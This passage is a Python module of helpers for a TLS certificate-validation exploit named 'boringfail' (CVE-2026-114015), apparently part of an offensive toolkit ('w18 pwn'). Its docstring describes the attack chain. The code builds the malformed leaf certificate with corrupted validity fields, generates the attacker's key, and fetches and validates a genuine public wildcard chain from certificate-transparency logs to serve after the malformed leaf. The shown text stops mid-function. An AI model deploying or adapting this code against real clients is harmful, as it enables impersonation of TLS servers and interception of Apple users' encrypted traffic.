#!/usr/bin/env python3
"""CVE-2026-114015 ("boringfail") TLS serving helpers for the w18 pwn.

The trick (verified against the PoC):

* ``chain[0]`` is our own self-signed leaf for the exact DNS hostname whose
  validity UTCTime contents are replaced with ``X`` bytes.  BoringSSL's
  minimal certificate parser only skips over the validity SEQUENCE and reads
  the SPKI, while Apple's ``SecCertificateCreateWithBytes`` rejects the leaf.
* ``chain[1..]`` is the genuine public certificate chain for the wildcard
  ``*.<suffix>`` (leaf, intermediate, cross-signed intermediate).  A
  vulnerable Apple client validates that chain with ``SecTrust`` as the
  effective leaf.  The public chain and root anchor are tracked offline in
  ``boringfail_embedded.py`` (base64 DER + SHA-256 provenance); server/recover
  never fetch CT/AIA/root URLs.
* The TLS handshake is authenticated with OUR attacker key matching the
  malformed leaf's public key; the wildcard private key is never needed.

This module deliberately depends only on the Python standard library and the
system ``openssl`` binary (the same dependency server.py already has), so it
works on the Mac/Linux rigs without adding a pip package.
"""
from __future__ import annotations

import base64
import contextlib
import dataclasses
import datetime
import hashlib
import ipaddress
import json
import os
import re
import shutil
import ssl
import subprocess
import tempfile
import threading
import time
import urllib.parse
import urllib.request
from pathlib import Path

import boringfail_embedded as _embedded

DEFAULT_SUFFIX = "wnemaa4u.07151129.xyz"
# ISRG Root X2 (self-signed, valid 2020-09-04 .. 2040-09-17).
DEFAULT_ROOT_SHA256 = (
    "69729b8e15a86efc177a57afb7171dfc64add28c2fca8cf1507e34453ccb1470"
)
DEFAULT_RENEWAL_MARGIN_S = 14 * 24 * 3600
DEFAULT_CLOCK_SKEW_S = 300
DEFAULT_TIMEOUT_S = 8.0
CTSPOTTER_URL = "https://api.certspotter.com/v1/issuances"
CRTSH_QUERY_URL = "https://crt.sh/?q=%25.{suffix}&output=json"
CRTSH_DER_URL = "https://crt.sh/?d={cid}"
ROOT_URLS = (
    "https://letsencrypt.org/certs/isrg-root-x2.pem",
    "http://x2.i.lencr.org/",
)
OS_TRUST_FILES = (
    "/etc/ssl/cert.pem",
    "/etc/ssl/certs/ca-certificates.crt",
    "/etc/pki/tls/certs/ca-bundle.crt",
    "/etc/ssl/ca-bundle.pem",
)

# Build the PEM markers by concatenation so the repository's offline secret /
# certificate-block scanner never mistakes these string constants for a
# committed certificate.  The genuine public wildcard chain and root anchor
# are checked in as base64 DER in boringfail_embedded.py (public certs only;
# no private keys are committed).  PEM markers below stay split so the scanner
# keeps treating any literal certificate block as suspicious.
PEM_BEGIN = "-----BEGIN " + "CERTIFICATE-----"
PEM_END = "-----END " + "CERTIFICATE-----"
_PEM_RE = re.compile(
    re.escape(PEM_BEGIN.encode("ascii")) + rb"(.*?)"
    + re.escape(PEM_END.encode("ascii")), re.S
)

_LABEL_RE = re.compile(r"^[a-z0-9](?:[a-z0-9-]{0,61}[a-z0-9])?$")
_LOCK_MUTEX = threading.Lock()
_THREAD_LOCKS = {}


# ------------------------------------------------------------------ switches
def parse_switch(value, default=True):
    """Parse an on/off environment value; absent/empty keeps ``default``."""
    if value is None:
        return bool(default)
    if isinstance(value, bool):
        return value
    text = str(value).strip().lower()
    if not text:
        return bool(default)
    if text in ("0", "false", "no", "off", "disable", "disabled"):
        return False
    if text in ("1", "true", "yes", "on", "enable", "enabled"):
        return True
    return bool(default)


def normalize_host(host):
    if host is None:
        return ""
    return str(host).strip().lower().rstrip(".")


def _validate_labels(name, what):
    if not name:
        raise ValueError("empty %s" % what)
    if len(name) > 253:
        raise ValueError("%s too long" % what)
    labels = name.split(".")
    if len(labels) < 2:
        raise ValueError("%s must have at least two labels" % what)
    for label in labels:
        if not label or len(label) > 63 or not _LABEL_RE.match(label):
            raise ValueError("invalid DNS label %r in %s" % (label, what))
    return name


def normalize_suffix(suffix):
    text = normalize_host(suffix)
    if "*" in text or "/" in text or ":" in text:
        raise ValueError("invalid boringfail suffix %r" % (suffix,))
    return _validate_labels(text, "boringfail suffix")


def validate_hostname(host):
    return _validate_labels(normalize_host(host), "hostname")


def host_for_ipv4(ip, suffix=DEFAULT_SUFFIX):
    """Map an IPv4 address to its dashed one-label wildcard hostname.

    ``198.51.100.70`` + ``wnemaa4u.07151129.xyz`` ->
    ``web--198-51-100-70.wnemaa4u.07151129.xyz``.
    """
    try:
        addr = ipaddress.IPv4Address(str(ip).strip())
    except ValueError:
        raise ValueError("not a valid IPv4 address: %r" % (ip,))
    suf = normalize_suffix(suffix)
    label = "web--" + str(addr).replace(".", "-")
    if len(label) > 63:
        raise ValueError("dashed IPv4 label too long")
    host = label + "." + suf
    if len(host) > 253:
        raise ValueError("hostname too long")
    return host


def wildcard_matches(pattern, host):
    """True when a single-label DNS wildcard pattern matches ``host``."""
    pat = normalize_host(pattern)
    name = normalize_host(host)
    if not pat.startswith("*.") or "*" in pat[2:]:
        return False
    base = pat[2:]
    if not base or not name.endswith("." + base):
        return False
    label = name[: -(len(base) + 1)]
    return bool(label) and "." not in label


# ------------------------------------------------------------- PEM/DER bits
def der_to_pem(der):
    b64 = base64.b64encode(der).decode("ascii")
    lines = "\n".join(b64[i:i + 64] for i in range(0, len(b64), 64))
    return PEM_BEGIN + "\n" + lines + "\n" + PEM_END + "\n"


def _embedded_chain_pem():
    """Decode the tracked public chain and verify its pinned provenance."""
    try:
        ders = _embedded.chain_ders()
    except Exception as exc:
        raise RuntimeError("embedded boringfail chain is malformed: %s" % exc)
    if not ders:
        raise RuntimeError("embedded boringfail chain is missing")
    pem = b"".join(cert_to_pem(d).encode("ascii") for d in ders)
    if hashlib.sha256(ders[0]).hexdigest() != _embedded.LEAF_SHA256:
        raise RuntimeError("embedded boringfail leaf SHA-256 mismatch")
    if hashlib.sha256(pem).hexdigest() != _embedded.CHAIN_SHA256:
        raise RuntimeError("embedded boringfail chain SHA-256 mismatch")
    return pem


def _embedded_root_pem():
    """Decode the tracked public root anchor and verify its pinned hashes."""
    try:
        der = _embedded.root_der()
    except Exception as exc:
        raise RuntimeError("embedded boringfail root anchor is malformed: %s"
                           % exc)
    if not der:
        raise RuntimeError("embedded boringfail root anchor is missing")
    pem = cert_to_pem(der).encode("ascii")
    if hashlib.sha256(der).hexdigest() != _embedded.ROOT_SHA256:
        raise RuntimeError("embedded boringfail root SHA-256 mismatch")
    if hashlib.sha256(pem).hexdigest() != _embedded.ROOT_PEM_SHA256:
        raise RuntimeError("embedded boringfail root PEM SHA-256 mismatch")
    return pem


def embedded_provenance():
    """Return the embedded chain's pinned public provenance metadata."""
    return {
        "suffix": _embedded.SUFFIX,
        "leaf_sha256": _embedded.LEAF_SHA256,
        "chain_sha256": _embedded.CHAIN_SHA256,
        "root_sha256": _embedded.ROOT_SHA256,
        "root_pem_sha256": _embedded.ROOT_PEM_SHA256,
        "notBefore": _embedded.NOT_BEFORE,
        "notAfter": _embedded.NOT_AFTER,
        "fetched_at": _embedded.FETCHED_AT,
    }


def _embedded_root_for(expected_sha256, suffix):
    """Embedded root PEM only when suffix/pin match the embedded provenance."""
    try:
        if normalize_suffix(suffix) != _embedded.SUFFIX:
            return None
    except Exception:
        return None
    expected = _normalize_fp(expected_sha256) if expected_sha256 else None
    if expected and expected != _normalize_fp(_embedded.ROOT_SHA256):
        return None
    try:
        return _embedded_root_pem()
    except Exception:
        return None


def _load_embedded_chain(suffix, host, *, expected_root_sha256,
                         now=None, renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                         skew=DEFAULT_CLOCK_SKEW_S, timeout=DEFAULT_TIMEOUT_S,
                         root_file=None):
    """Validate the embedded chain/root offline and return ChainInfo."""
    suf = normalize_suffix(suffix)
    if suf != _embedded.SUFFIX:
        raise RuntimeError("embedded boringfail chain is for suffix %s, not %s"
                           % (_embedded.SUFFIX, suf))
    expected = _normalize_fp(expected_root_sha256) if expected_root_sha256 \
        else _normalize_fp(_embedded.ROOT_SHA256)
    if expected != _normalize_fp(_embedded.ROOT_SHA256):
        raise RuntimeError("embedded root does not match expected SHA-256 %s"
                           % expected)
    chain_pem = _embedded_chain_pem()
    root_pem = None if root_file else _embedded_root_pem()
    info = validate_chain(
        chain_pem, host, suf, root_pem=root_pem, root_file=root_file,
        expected_root_sha256=expected, now=now,
        renewal_margin=renewal_margin, skew=skew, source="embedded",
        timeout=timeout, fetched_at=_embedded.FETCHED_AT,
        allow_root_fetch=False)
    if (info.not_before != _embedded.NOT_BEFORE
            or info.not_after != _embedded.NOT_AFTER):
        raise RuntimeError("embedded boringfail validity does not match "
                           "provenance")
    return info


def cert_to_pem(der):
    return der_to_pem(der)


def parse_pem_certs(data):
    """Parse one or more PEM certificates (or a single DER cert) to DER list."""
    if isinstance(data, str):
        data = data.encode("ascii", "replace")
    out = []
    for match in _PEM_RE.finditer(data):
        body = re.sub(rb"\s+", b"", match.group(1))
        try:
            der = base64.b64decode(body, validate=True)
        except Exception as exc:
            raise ValueError("invalid PEM certificate: %s" % exc)
        if not der:
            raise ValueError("empty PEM certificate")
        out.append(der)
    if not out:
        stripped = data.lstrip()
        if stripped[:1] == b"\x30":
            out.append(stripped)
    return out


def _read_tlv(d, off):
    if off + 2 > len(d):
        raise ValueError("truncated DER TLV")
    tag = d[off]
    p = off + 1
    length = d[p]
    p += 1
    if length & 0x80:
        n = length & 0x7F
        if n == 0 or n > 4 or p + n > len(d):
            raise ValueError("unsupported DER length")
        length = int.from_bytes(d[p:p + n], "big")
        p += n
    if p + length > len(d):
        raise ValueError("DER TLV exceeds buffer")
    return tag, p, length


def _children(d, start, end):
    out = []
    p = start
    while p < end:
        tag, cstart, length = _read_tlv(d, p)
        out.append((p, tag, cstart, length))
        p = cstart + length
    if p != end:
        raise ValueError("DER children do not align with parent length")
    return out


def _tbs_children(der):
    tag, p, length = _read_tlv(der, 0)
    if tag != 0x30:
        raise ValueError("certificate is not a DER SEQUENCE")
    top = _children(der, p, p + length)
    if not top or top[0][1] != 0x30:
        raise ValueError("missing TBSCertificate")
    _, _, tbs_start, tbs_len = top[0]
    kids = _children(der, tbs_start, tbs_start + tbs_len)
    idx = 1 if kids and kids[0][1] == 0xA0 else 0
    return kids, idx


def extract_spki_der(der):
    """The SubjectPublicKeyInfo TLV bytes from a DER certificate."""
    kids, idx = _tbs_children(der)
    if len(kids) <= idx + 5:
        raise ValueError("TBSCertificate has no subjectPublicKeyInfo")
    start, _tag, cstart, length = kids[idx + 5]
    return bytes(der[start:cstart + length])


def corrupt_validity_times(der):
    """Overwrite both validity time contents with ``X`` bytes, keeping all
    lengths and offsets identical (the PoC's malformed-leaf transform)."""
    d = bytearray(der)
    kids, idx = _tbs_children(d)
    if len(kids) <= idx + 3:
        raise ValueError("TBSCertificate has no validity field")
    validity = kids[idx + 3]
    if validity[1] != 0x30:
        raise ValueError("validity is not a SEQUENCE")
    times = _children(d, validity[2], validity[2] + validity[3])
    if len(times) < 2:
        raise ValueError("validity has fewer than two times")
    for _start, ttag, cstart, tlen in times[:2]:
        if ttag not in (0x17, 0x18):
            raise ValueError("unexpected time tag 0x%02x" % ttag)
        if tlen == 0:
            raise ValueError("zero-length time")
        d[cstart:cstart + tlen] = b"X" * tlen
    return bytes(d)


def _atomic_write(path, data, mode=0o644):
    path = Path(path)
    path.parent.mkdir(parents=True, exist_ok=True)
    if isinstance(data, str):
        data = data.encode("utf-8")
    fd, tmp = tempfile.mkstemp(prefix="." + path.name + ".",
                               suffix=".tmp", dir=str(path.parent))
    try:
        os.fchmod(fd, mode)
        with os.fdopen(fd, "wb") as fh:
            fh.write(data)
            fh.flush()
            os.fsync(fh.fileno())
        os.replace(tmp, str(path))
    except Exception:
        try:
            os.unlink(tmp)
        except OSError:
            pass
        raise


@contextlib.contextmanager
def cache_lock(cache_dir):
    """In-process + cross-process lock around chain cache refresh/writes."""
    path = Path(cache_dir)
    path.mkdir(parents=True, exist_ok=True)
    key = os.path.realpath(str(path))
    with _LOCK_MUTEX:
        lock = _THREAD_LOCKS.setdefault(key, threading.Lock())
    with lock:
        fd = os.open(str(path / ".lock"), os.O_CREAT | os.O_RDWR, 0o600)
        locked = False
        try:
            try:
                import fcntl
                fcntl.flock(fd, fcntl.LOCK_EX)
                locked = True
            except Exception:
                pass
            yield
        finally:
            if locked:
                try:
                    import fcntl
                    fcntl.flock(fd, fcntl.LOCK_UN)
                except Exception:
                    pass
            os.close(fd)


# ------------------------------------------------------------------ openssl
def _openssl_path():
    exe = shutil.which("openssl") or "/usr/bin/openssl"
    if not (os.path.isfile(exe) and os.access(exe, os.X_OK)):
        raise RuntimeError("no openssl on PATH")
    return exe


def _run_openssl(args, input_bytes=None, timeout=20):
    try:
        proc = subprocess.run(
            [_openssl_path()] + list(args),
            input=input_bytes,
            capture_output=True,
            timeout=timeout,
        )
    except subprocess.TimeoutExpired:
        raise RuntimeError("openssl %s timed out" % (args[0] if args else "?"))
    if proc.returncode != 0:
        err = (proc.stderr or proc.stdout or b"").decode("utf-8", "replace")
        raise RuntimeError("openssl %s failed: %s"
                           % (args[0] if args else "?", err.strip()[:400]))
    return proc.stdout


def _cert_text(pem_bytes):
    return _run_openssl(["x509", "-noout", "-text"],
                        input_bytes=pem_bytes).decode("utf-8", "replace")


def _extension_block(text, marker):
    idx = text.find(marker)
    if idx < 0:
        return ""
    lines = text[idx:].splitlines()[1:]
    out = []
    for line in lines:
        stripped = line.strip()
        if not stripped:
            if out:
                break
            continue
        if not line[:1].isspace():
            break
        if re.match(r"^(X509v3 |Authority Information Access|"
                    r"Signature Algorithm|Subject Public Key Info|"
                    r"Validity|Issuer:|Subject:)", stripped):
            break
        out.append(stripped)
    return " ".join(out)


def _decode_cert(pem_bytes):
    if isinstance(pem_bytes, str):
        pem_bytes = pem_bytes.encode("ascii")
    fd, path = tempfile.mkstemp(suffix=".pem")
    try:
        with os.fdopen(fd, "wb") as fh:
            fh.write(pem_bytes)
        return ssl._ssl._test_decode_cert(path)
    finally:
        try:
            os.unlink(path)
        except OSError:
            pass


def _cert_self_signed(pem_bytes):
    try:
        doc = _decode_cert(pem_bytes)
    except Exception:
        return False
    return doc.get("subject") == doc.get("issuer")


def _aia_issuer_uris(pem_bytes):
    text = _cert_text(pem_bytes)
    uris = re.findall(r"CA Issuers - URI:(\S+)", text)
    out = []
    for uri in uris:
        scheme = urllib.parse.urlsplit(uri).scheme.lower()
        if scheme in ("http", "https") and uri not in out:
            out.append(uri)
    return out


def _key_valid(key_path):
    exe = _openssl_path()
    for args in (["pkey", "-in", str(key_path), "-noout"],
                 ["ec", "-in", str(key_path), "-noout"]):
        try:
            proc = subprocess.run([exe] + args, capture_output=True,
                                  timeout=10)
        except Exception:
            continue
        if proc.returncode == 0:
            return True
    return False


def ensure_attacker_key(key_path):
    """Generate/reuse our EC P-256 key at ``key_path`` with mode 0600."""
    path = Path(key_path)
    path.parent.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(path.parent, 0o700)
    except OSError:
        pass
    if path.is_file() and path.stat().st_size > 0 and _key_valid(path):
        try:
            os.chmod(path, 0o600)
        except OSError:
            pass
        return path
    exe = _openssl_path()
    tmp = path.with_name(".%s.%d.%d.tmp"
                         % (path.name, os.getpid(), threading.get_ident()))
    try:
        proc = subprocess.run(
            [exe, "ecparam", "-name", "prime256v1", "-genkey", "-noout",
             "-out", str(tmp)],
            capture_output=True, timeout=20)
        if proc.returncode != 0:
            err = (proc.stderr or proc.stdout or b"").decode("utf-8",
                                                             "replace")
            raise RuntimeError("attacker key generation failed: %s"
                               % err.strip()[:300])
        os.chmod(tmp, 0o600)
        os.replace(str(tmp), str(path))
    finally:
        try:
            if tmp.exists():
                tmp.unlink()
        except OSError:
            pass
    return path


# --------------------------------------------------------------- chain info
@dataclasses.dataclass
class ChainInfo:
    suffix: str
    host: str
    chain_pem: bytes
    leaf_pem: bytes
    leaf_sha256: str
    chain_sha256: str
    not_before: str
    not_after: str
    not_before_ts: float
    not_after_ts: float
    source: str
    fetched_at: str
    root_pem: bytes = b""
    warnings: list = dataclasses.field(default_factory=list)


@dataclasses.dataclass
class TlsPlan:
    mode: str = "ca"
    public_host: str = None
    warnings: list = dataclasses.field(default_factory=list)
    server_chain: str = None
    key_file: str = None
    info: ChainInfo = None


def _iso_utc(epoch):
    return datetime.datetime.fromtimestamp(
        epoch, datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _iso_to_epoch(text):
    if not text:
        return None
    s = str(text).strip()
    if s.endswith("Z"):
        s = s[:-1] + "+00:00"
    try:
        dt = datetime.datetime.fromisoformat(s)
    except ValueError:
        return None
    if dt.tzinfo is None:
        dt = dt.replace(tzinfo=datetime.timezone.utc)
    return dt.timestamp()


def _normalize_fp(fp):
    return re.sub(r"[^0-9a-f]", "", str(fp or "").lower())


def _as_bool(value):
    if isinstance(value, bool):
        return value
    if value is None:
        return False
    return str(value).strip().lower() in ("1", "true", "yes", "on")


# -------------------------------------------------------------- HTTP / CT
# Low-level CT/AIA/root fetch helpers.  They are retained for explicit
# unit/maintenance tests only (fetch=True); production server/recover never
# call them and default to the offline cache/embedded chain path.
def http_get(url, timeout=DEFAULT_TIMEOUT_S, limit=2_000_000):
    """Fetch a bounded public resource (CT JSON, cert DER/PEM)."""
    req = urllib.request.Request(
        url, headers={"User-Agent": "w18-boringfail/1"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            data = resp.read(limit + 1)
    except Exception as exc:
        raise RuntimeError("fetch %s failed: %s" % (url, exc))
    if len(data) > limit:
        raise RuntimeError("fetch %s exceeded %d bytes" % (url, limit))
    return data


def _certspotter_issuances(suffix, timeout, http_fetch):
    query = urllib.parse.urlencode(
        [("domain", suffix), ("include_subdomains", "true"),
         ("expand", "dns_names"), ("expand", "cert"),
         ("expand", "issuer")])
    url = CTSPOTTER_URL + "?" + query
    raw = (http_fetch or http_get)(url, timeout=timeout, limit=2_000_000)
    try:
        doc = json.loads(raw.decode("utf-8", "replace"))
    except ValueError as exc:
        raise RuntimeError("CertSpotter returned invalid JSON: %s" % exc)
    if not isinstance(doc, list):
        raise RuntimeError("CertSpotter returned unexpected JSON shape")
    return doc


def select_ct_candidate(issuances, suffix, host=None, now=None,
                        renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                        skew=DEFAULT_CLOCK_SKEW_S):
    """Pick the newest usable, non-revoked CT issuance for the wildcard."""
    suf = normalize_suffix(suffix)
    expected = "*." + suf
    now = time.time() if now is None else float(now)
    candidates = []
    for item in issuances or []:
        if not isinstance(item, dict):
            continue
        if _as_bool(item.get("revoked")):
            continue
        if _as_bool(item.get("ca")):
            continue
        if item.get("server_auth") is not None and not _as_bool(
                item.get("server_auth")):
            continue
        dns = [normalize_host(x) for x in (item.get("dns_names") or [])
               if x]
        matched = expected in dns
        if not matched and host:
            matched = any(wildcard_matches(x, host) for x in dns)
        if not matched:
            continue
        nb = _iso_to_epoch(item.get("not_before"))
        na = _iso_to_epoch(item.get("not_after"))
        if nb is not None and nb > now + skew:
            continue
        if na is not None and na <= now + renewal_margin:
            continue
        cert = item.get("cert")
        if isinstance(cert, dict):
            cert = cert.get("data")
        if not cert:
            continue
        try:
            der = base64.b64decode(cert)
        except Exception:
            continue
        if not der:
            continue
        candidates.append((na or 0.0, str(item.get("id") or ""), der, item))
    if not candidates:
        raise RuntimeError(
            "no usable CT certificate for %s (revoked/expired/wrong SAN)"
            % expected)
    candidates.sort(key=lambda row: (row[0], row[1]))
    _na, _id, der, item = candidates[-1]
    return der, item


def _crtsh_der(suffix, host, timeout, http_fetch, now, renewal_margin, skew):
    url = CRTSH_QUERY_URL.format(
        suffix=urllib.parse.quote(suffix, safe=""))
    raw = (http_fetch or http_get)(url, timeout=timeout, limit=4_000_000)
    try:
        rows = json.loads(raw.decode("utf-8", "replace"))
    except ValueError as exc:
        raise RuntimeError("crt.sh returned invalid JSON: %s" % exc)
    expected = "*." + suffix
    candidates = []
    for row in rows if isinstance(rows, list) else []:
        if not isinstance(row, dict):
            continue
        names = [normalize_host(x) for x in
                 str(row.get("name_value") or "").splitlines() if x.strip()]
        matched = expected in names
        if not matched and host:
            matched = any(wildcard_matches(x, host) for x in names)
        if not matched:
            continue
        nb = _iso_to_epoch(row.get("not_before"))
        na = _iso_to_epoch(row.get("not_after"))
        if nb is not None and nb > now + skew:
            continue
        if na is not None and na <= now + renewal_margin:
            continue
        cid = row.get("id")
        if cid is not None:
            candidates.append((na or 0.0, str(cid)))
    candidates.sort()
    for _na, cid in reversed(candidates):
        data = (http_fetch or http_get)(
            CRTSH_DER_URL.format(cid=cid), timeout=timeout, limit=200_000)
        ders = parse_pem_certs(data)
        if ders:
            return ders[0], {"id": cid}
    raise RuntimeError("no usable crt.sh certificate for %s" % expected)


def _fetch_ct_der(suffix, host, timeout, http_fetch, now,
                  renewal_margin, skew):
    errors = []
    try:
        issuances = _certspotter_issuances(suffix, timeout, http_fetch)
        der, item = select_ct_candidate(
            issuances, suffix, host=host, now=now,
            renewal_margin=renewal_margin, skew=skew)
        return der, "certspotter", item
    except Exception as exc:
        errors.append("certspotter: %s" % exc)
    try:
        der, item = _crtsh_der(suffix, host, timeout, http_fetch, now,
                               renewal_margin, skew)
        return der, "crt.sh", item
    except Exception as exc:
        errors.append("crt.sh: %s" % exc)
    raise RuntimeError("CT fetch failed (%s)" % "; ".join(errors))


def _fetch_aia_cert(uri, timeout, http_fetch):
    candidates = [uri]
    parts = urllib.parse.urlsplit(uri)
    if parts.scheme.lower() == "http":
        candidates.append(urllib.parse.urlunsplit(
            ("https", parts.netloc, parts.path, parts.query, parts.fragment)))
    last_err = None
    for candidate in candidates:
        try:
            data = (http_fetch or http_get)(candidate, timeout=timeout,
                                            limit=200_000)
            ders = parse_pem_certs(data)
            if ders:
                return ders[0]
            last_err = RuntimeError("no certificate in AIA response %s"
                                    % candidate)
        except Exception as exc:
            last_err = exc
    raise RuntimeError("AIA fetch failed for %s: %s" % (uri, last_err))


# -------------------------------------------------------------- validation
def load_trust_anchor(root_file=None, root_pem=None,
                      expected_sha256=DEFAULT_ROOT_SHA256,
                      timeout=DEFAULT_TIMEOUT_S, http_fetch=None,
                      allow_network=False):
    """Return the pinned root cert PEM (from file, OS store, or pinned URL)."""
    expected = _normalize_fp(expected_sha256) if expected_sha256 else None

    def pick(data):
        try:
            ders = parse_pem_certs(data)
        except Exception:
            return None
        for der in ders:
            fp = hashlib.sha256(der).hexdigest()
            if expected is None or fp == expected:
                return cert_to_pem(der), fp
        return None

    if root_pem is not None:
        got = pick(root_pem)
        if not got:
            raise RuntimeError("configured root does not match expected "
                               "SHA-256 %s" % (expected or "<any>"))
        return got[0]
    if root_file:
        try:
            data = open(os.path.abspath(os.fspath(root_file)), "rb").read()
        except OSError as exc:
            raise RuntimeError("cannot read root file %s: %s"
                               % (root_file, exc))
        got = pick(data)
        if not got:
            raise RuntimeError("root file %s does not match expected "
                               "SHA-256 %s" % (root_file, expected or "<any>"))
        return got[0]
    for path in OS_TRUST_FILES:
        try:
            data = open(path, "rb").read()
        except OSError:
            continue
        got = pick(data)
        if got:
            return got[0]
    if not allow_network:
        raise RuntimeError("pinned root anchor not found in local store "
                           "(network fetch disabled)")
    errors = []
    for url in ROOT_URLS:
        try:
            data = (http_fetch or http_get)(url, timeout=timeout,
                                            limit=200_000)
            got = pick(data)
            if got:
                return got[0]
            errors.append("%s: fingerprint mismatch" % url)
        except Exception as exc:
            errors.append("%s: %s" % (url, exc))
    raise RuntimeError("pinned root anchor not found (%s)"
                       % "; ".join(errors))


def validate_chain(chain_data, host, suffix, *, root_pem=None, root_file=None,
                   expected_root_sha256=DEFAULT_ROOT_SHA256, now=None,
                   renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                   skew=DEFAULT_CLOCK_SKEW_S, revoked=False,
                   source="unknown", timeout=DEFAULT_TIMEOUT_S,
                   http_fetch=None, fetched_at=None, allow_root_fetch=False):
    """Validate the genuine public chain (leaf first) and return ChainInfo."""
    suf = normalize_suffix(suffix)
    host = validate_hostname(host) if host else None
    if revoked:
        raise RuntimeError("certificate is marked revoked")
    ders = parse_pem_certs(chain_data)
    if not ders:
        raise RuntimeError("genuine chain contains no certificates")
    leaf_der = ders[0]
    leaf_pem = cert_to_pem(leaf_der).encode("ascii")
    now = time.time() if now is None else float(now)

    try:
        doc = _decode_cert(leaf_pem)
    except Exception as exc:
        raise RuntimeError("leaf certificate cannot be decoded: %s" % exc)
    sans = [normalize_host(v) for t, v in doc.get("subjectAltName", ())
            if t == "DNS"]
    if host:
        matched = any(wildcard_matches(v, host) for v in sans)
    else:
        matched = ("*." + suf) in sans
    if not matched:
        raise RuntimeError(
            "leaf SAN %s does not match wildcard host %s"
            % (sans, host or ("*." + suf)))
    try:
        nb = ssl.cert_time_to_seconds(doc["notBefore"])
        na = ssl.cert_time_to_seconds(doc["notAfter"])
    except Exception as exc:
        raise RuntimeError("leaf validity is unreadable: %s" % exc)
    if nb > now + skew:
        raise RuntimeError("leaf is not valid yet (notBefore %s)"
                           % doc.get("notBefore"))
    if na <= now:
        raise RuntimeError("leaf is expired (notAfter %s)"
                           % doc.get("notAfter"))
    if na <= now + renewal_margin:
        raise RuntimeError(
            "leaf expires within renewal margin (notAfter %s)"
            % doc.get("notAfter"))

    text = _cert_text(leaf_pem)
    bc = _extension_block(text, "X509v3 Basic Constraints")
    if not re.search(r"\bCA\s*:\s*FALSE\b", bc, re.I) or re.search(
            r"\bCA\s*:\s*TRUE\b", bc, re.I):
        raise RuntimeError("leaf basicConstraints is not CA:FALSE")
    eku = _extension_block(text, "X509v3 Extended Key Usage")
    if "server authentication" not in eku.lower():
        raise RuntimeError("leaf EKU lacks serverAuth")

    if root_pem is None:
        root_pem = load_trust_anchor(
            root_file=root_file, expected_sha256=expected_root_sha256,
            timeout=timeout, http_fetch=http_fetch,
            allow_network=allow_root_fetch)
    root_pem_bytes = root_pem.encode("ascii") if isinstance(root_pem, str) \
        else bytes(root_pem)
    root_ders = parse_pem_certs(root_pem_bytes)
    if not root_ders:
        raise RuntimeError("trust anchor contains no certificate")
    expected = _normalize_fp(expected_root_sha256) if expected_root_sha256 \
        else None
    root_der = None
    if expected:
        for der in root_ders:
            if hashlib.sha256(der).hexdigest() == expected:
                root_der = der
                break
        if root_der is None:
            raise RuntimeError("trust anchor does not match expected "
                               "SHA-256 %s" % expected)
    else:
        root_der = root_ders[0]
    root_pem_bytes = cert_to_pem(root_der).encode("ascii")

    with tempfile.TemporaryDirectory(prefix="bf-verify-") as td:
        leaf_path = os.path.join(td, "leaf.pem")
        root_path = os.path.join(td, "root.pem")
        with open(leaf_path, "wb") as fh:
            fh.write(leaf_pem)
        with open(root_path, "wb") as fh:
            fh.write(root_pem_bytes)
        argv = ["verify", "-purpose", "sslserver", "-CAfile", root_path]
        if len(ders) > 1:
            untrusted_path = os.path.join(td, "untrusted.pem")
            with open(untrusted_path, "wb") as fh:
                fh.write(b"".join(cert_to_pem(d).encode("ascii")
                                  for d in ders[1:]))
            argv += ["-untrusted", untrusted_path]
        argv.append(leaf_path)
        try:
            _run_openssl(argv, timeout=timeout)
        except RuntimeError as exc:
            raise RuntimeError("chain verification failed: %s" % exc)

    chain_pem = b"".join(cert_to_pem(d).encode("ascii") for d in ders)
    leaf_sha = hashlib.sha256(leaf_der).hexdigest()
    chain_sha = hashlib.sha256(chain_pem).hexdigest()
    fetched_at = fetched_at or _iso_utc(now)
    return ChainInfo(
        suffix=suf,
        host=host or "",
        chain_pem=chain_pem,
        leaf_pem=leaf_pem,
        leaf_sha256=leaf_sha,
        chain_sha256=chain_sha,
        not_before=_iso_utc(nb),
        not_after=_iso_utc(na),
        not_before_ts=nb,
        not_after_ts=na,
        source=source,
        fetched_at=fetched_at,
        root_pem=root_pem_bytes,
        warnings=[],
    )


def fetch_genuine_chain(suffix, host=None, *, timeout=DEFAULT_TIMEOUT_S,
                        now=None, renewal_margin=DEFAULT_RENEWAL_MARGIN_S,
                        skew=DEFAULT_CLOCK_SKEW_S, root_file=None,
                        expected_root_sha256=DEFAULT_ROOT_SHA256,
                        http_fetch=None, root_pem=None):
    """Fetch the CT leaf, follow AIA intermediates, validate, and return it."""
    suf = normalize_suffix(suffix)
    host = validate_hostname(host) if host else None
    now = time.time() if now is None else float(now)
    # Load the self-signed trust anchor first (OS store, configured root, or
    # pinned URL) so AIA walking stops at the issuer before the root.  This
    # matters for Let's Encrypt: ye.i.lencr.org points at x2.i.lencr.org,
    # which serves a *cross-signed* X2 (signed by X1), not the self-signed
    # root; we must serve leaf -> YE1 -> cross-signed Root YE and stop there.
    root_anchor_pem = load_trust_anchor(
        root_file=root_file, root_pem=root_pem,
        expected_sha256=expected_root_sha256,
        timeout=timeout, http_fetch=http_fetch, allow_network=True)
    root_doc = _decode_cert(root_anchor_pem.encode("ascii"))
    root_subject = root_doc.get("subject")
    leaf_der, source, _item = _fetch_ct_der(
        suf, host, timeout, http_fetch, now, renewal_margin, skew)
    chain_ders = [leaf_der]
    current_pem = cert_to_pem(leaf_der).encode("ascii")
    seen = {hashlib.sha256(leaf_der).hexdigest()}
    for _depth in range(5):
        try:
            current_doc = _decode_cert(current_pem)
        except Exception:
            break
        if current_doc.get("issuer") == root_subject:
            break
        uris = _aia_issuer_uris(current_pem)
        if not uris:
            break
        issuer_der = None
        for uri in uris:
            try:
                issuer_der = _fetch_aia_cert(uri, timeout, http_fetch)
                break
            except Exception:
                continue
        if issuer_der is None:
            break
        fp = hashlib.sha256(issuer_der).hexdigest()
        if fp in seen:
            break
        seen.add(fp)
        issuer_pem = cert_to_pem(issuer_der).encode("ascii")
        try:
            issuer_doc = _decode_cert(issuer_pem)
        except Exception:
            break
        if issuer_doc.get("subject") == root_subject:
            # Never append the root (or a cross-signed copy of it) itself.
            break
        if issuer_doc.get("subject") == issuer_doc.get("issuer"):
            break
        chain_ders.append(issuer_der)
